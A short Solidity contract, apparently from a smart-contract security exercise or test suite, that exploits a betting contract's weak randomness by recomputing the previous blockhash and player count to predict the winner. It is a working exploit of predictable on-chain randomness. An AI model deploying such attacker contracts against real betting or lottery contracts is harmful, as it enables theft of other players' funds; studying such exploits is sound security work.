// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {BlockhashBetting} from "./BlockhashBetting.sol";
import {ConditionalBettingAttacker} from "./ConditionalBettingAttacker.sol";

contract BlockhashAttacker is ConditionalBettingAttacker {
    constructor(BlockhashBetting target_) ConditionalBettingAttacker(target_) {}

    function predictedWinner() public view override returns (address) {
        address[] memory players = target.getPlayers();
        bytes32 entropy = blockhash(block.number - 1);
        uint256 randomness = uint256(keccak256(abi.encodePacked(entropy, players.length)));
        return players[randomness % players.length];
    }
}
